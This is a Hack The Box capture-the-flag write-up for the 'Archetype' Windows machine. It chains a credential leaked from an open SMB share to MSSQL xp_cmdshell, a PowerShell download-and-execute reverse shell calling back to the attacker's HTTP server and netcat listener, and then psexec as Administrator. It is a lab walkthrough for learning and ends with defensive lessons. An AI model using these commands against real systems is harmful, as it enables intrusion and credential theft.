# HTB: Archetype — Writeup

**Difficulty:** Easy
**OS:** Windows
**Platform:** [Hack The Box](https://www.hackthebox.com/)

A Windows Active Directory box built around a classic MSSQL misconfiguration chain: an anonymously-readable SMB share leaks a plaintext credential, those credentials unlock `xp_cmdshell` on the SQL service, and command history left behind by the service account hands over domain admin.

---

## Table of Contents

- [Summary](#summary)
- [Tools Used](#tools-used)
- [1. Reconnaissance](#1-reconnaissance)
- [2. Enumeration](#2-enumeration)
- [3. Initial Foothold](#3-initial-foothold)
- [4. Privilege Escalation](#4-privilege-escalation)
- [5. Flags](#5-flags)
- [Key Takeaways](#key-takeaways)

---

## Summary

| Stage | Technique |
|---|---|
| Recon | Nmap TCP scan |
| Enumeration | SMB null-session share listing |
| Initial access | Credentials leaked in an SSIS `.dtsConfig` file on an open share |
| Foothold | `impacket-mssqlclient` → `xp_cmdshell` → staged PowerShell reverse shell |
| Privilege escalation | Plaintext admin password left in `sql_svc`'s PowerShell command history |
| Impact | `impacket-psexec` as Administrator → `NT AUTHORITY\SYSTEM` |

## Tools Used

- [Nmap](https://nmap.org/)
- [smbclient](https://www.samba.org/samba/docs/current/man-html/smbclient.1.html)
- [Impacket](https://github.com/fortra/impacket) (`mssqlclient.py`, `psexec.py`)
- [Netcat](https://en.wikipedia.org/wiki/Netcat)
- [PentestMonkey PowerShell reverse shell (`powershell#2`)](https://github.com/pentestmonkey/powershell-reverse-shell)
- Python 3 `http.server`

---

## 1. Reconnaissance

Started with a full TCP port and service/version scan against the target.

```bash
nmap -sCVT -p- 10.129.95.187 --min-rate=3000
```

![Nmap top ports scan](images/01-nmap-top-ports-scan.png)
![Nmap service scan continued](images/02-nmap-service-scan-part2.png)

Key findings:

| Port | Service | Version |
|---|---|---|
| 135 | MSRPC | Microsoft Windows RPC |
| 139/445 | SMB | Windows Server 2019 Standard 17763 |
| 1433 | MSSQL | Microsoft SQL Server 2017 RTM |
| 5985/47001 | HTTP | Microsoft HTTPAPI 2.0 |
| 49664–49669 | MSRPC | Dynamic RPC ports |

Notably, `smb-security-mode` reported `account_used: guest` and message signing was **disabled by default** — a strong hint that anonymous/guest SMB access is in play.

![SMB OS discovery](images/03-nmap-smb-os-discovery.png)

The host resolves to computer name **ARCHETYPE**, workgroup `WORKGROUP` — this is a standalone box, not domain-joined.

## 2. Enumeration

With guest SMB access suspected, shares were listed anonymously:

```bash
smbclient -L //10.129.95.187
```

![smbclient share listing](images/04-smbclient-list-shares.png)

Alongside the usual administrative shares (`ADMIN$`, `C$`, `IPC$`), a **non-default share called `backups`** stood out. Connecting to it revealed an SSIS package configuration file, `prod.dtsConfig`, which was downloaded and read:

```bash
cat prod.dtsConfig
```

![dtsConfig contents](images/05-dtsconfig-leaked-credentials.png)

The file is a standard SQL Server Integration Services connection-string config, and — as is common with these — it stores its `ConnectionString` property in **plaintext**:

```
Data Source=.;Password=M3g4c0rp123;User ID=ARCHETYPE\sql_svc;Initial Catalog=Catalog;Provider=SQLNCLI10.1;Persist Security Info=True;Auto Translate=False;
```

This hands over a working domain login: **`ARCHETYPE\sql_svc` / `M3g4c0rp123`**.

## 3. Initial Foothold

The leaked credentials authenticate against the MSSQL instance found in recon. Used Impacket's `mssqlclient.py` with Windows authentication:

```bash
impacket-mssqlclient -windows-auth 'ARCHETYPE/sql_svc:M3g4c0rp123@10.129.95.187'
```

![MSSQL login via impacket](images/06-mssqlclient-login.png)

Once connected, the client's built-in `help` command was used to review available post-exploitation primitives:

![mssqlclient help menu](images/07-mssqlclient-help-menu.png)

`xp_cmdshell` — the extended stored procedure that lets MSSQL execute OS commands — stood out immediately as the path to code execution. It's disabled by default in SQL Server but can be re-enabled by any login with sufficient privileges:

```sql
enable_xp_cmdshell
EXEC xp_cmdshell 'whoami';
```

![Enabling xp_cmdshell, confirming execution](images/08-enable-xp-cmdshell-whoami.png)

This confirmed command execution as `archetype\sql_svc`. From here, a proper interactive shell was staged:

1. Downloaded [pentestmonkey's `powershell#2` reverse shell](https://github.com/pentestmonkey/powershell-reverse-shell), edited it to point at the attack box's IP/port.
2. Served it over HTTP from the same directory:

```bash
python3 -m http.server 5959 -b 10.10.17.205
```

![Python HTTP server](images/09-python-http-server-serving-payload.png)

3. Started a Netcat listener to catch the callback:

```bash
nc -lvnp 9001
```

![Netcat listener](images/10-netcat-listener.png)

4. Triggered the download-and-execute via `xp_cmdshell`:

```sql
EXEC xp_cmdshell 'echo IEX (New-Object Net.WebClient).DownloadString("http://10.10.17.205:5959/winsh.ps1") | powershell -noprofile';
```

![Triggering the payload via xp_cmdshell](images/11-xp-cmdshell-download-execute.png)

The listener caught the callback, landing a shell as `archetype\sql_svc`:

![Reverse shell received as sql_svc](images/12-reverse-shell-received.png)

The user flag was found on this account's desktop:

```powershell
cd Desktop
ls
cat user.txt
```

![user.txt location](images/13-user-flag-location.png)
![user.txt contents](images/14-user-flag-contents.png)

## 4. Privilege Escalation

With a foothold established, the next step was to look for anything `sql_svc` left behind. PowerShell conveniently keeps a persistent command history file per user:

```powershell
type C:\Users\sql_svc\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

![PowerShell history revealing admin credentials](images/15-powershell-history-admin-creds.png)

The history contained a previous command mapping a share using the **local Administrator's plaintext password**, left over from whoever provisioned the `backups` share originally:

```
net.exe use T: \\Archetype\backups /user:administrator MEGACORP_4dm1n!!
```

Credentials: **`Administrator` / `MEGACORP_4dm1n!!`**

Armed with these credentials, Impacket's `psexec.py` was used to get a SYSTEM-level shell directly:

```bash
impacket-psexec 'ARCHETYPE/administrator:MEGACORP_4dm1n!!@10.129.95.187'
```

![psexec as Administrator, NT AUTHORITY\SYSTEM](images/16-psexec-admin-system-shell.png)

This confirmed `nt authority\system` — full administrative control of the host.

## 5. Flags

| Flag | Location | Screenshot |
|---|---|---|
| `user.txt` | `C:\Users\sql_svc\Desktop\user.txt` | [14-user-flag-contents.png](images/14-user-flag-contents.png) |
| `root.txt` | `C:\Users\Administrator\Desktop\root.txt` | [17-root-flag-contents.png](images/17-root-flag-contents.png) |

```powershell
type C:\Users\Administrator\Desktop\root.txt
```

![root.txt contents](images/17-root-flag-contents.png)

---

## Key Takeaways

- **Never store plaintext credentials in configuration files**, especially not on shares reachable without authentication. SSIS `.dtsConfig` files are a known credential-leakage vector and should be encrypted (`Sensitive` property + package protection level) or kept off shared storage entirely.
- **`xp_cmdshell` should remain disabled** in production unless explicitly required, and the SQL login used by applications should follow least privilege — it should not have the rights to re-enable it.
- **PowerShell command history is persistent across sessions** (`PSReadLine\ConsoleHost_history.txt`). Never pass secrets as plaintext CLI arguments — use `Get-Credential`, environment variables scrubbed after use, or a secrets vault instead.
- **Credential reuse across privilege tiers** (the same password used for a service account task and later for an admin-level operation) is a single point of failure — one leak compromises both tiers.

---

*This writeup is for educational purposes as part of completing a Hack The Box lab.*
